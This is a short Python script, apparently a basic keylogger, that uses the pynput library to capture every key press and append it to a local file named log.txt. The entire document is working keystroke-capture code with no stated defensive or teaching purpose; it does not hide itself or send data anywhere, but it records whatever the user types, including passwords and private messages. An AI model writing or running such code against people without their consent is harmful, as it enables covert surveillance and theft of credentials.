from pynput.keyboard import Listener

# funtion to log key strokes
def log_keystrokes(key):
    key = str(key).replace("'", "") # clean up key format
    with open("log.txt", "a") as log_file:
        log_file.write(key + "\n")

# function to listen to key strokes
def start_logging():
    with Listener(on_press=log_keystrokes) as listener:
        listener.join()

if __name__ == "__main__":
    print("Key logger is running")
    start_logging()
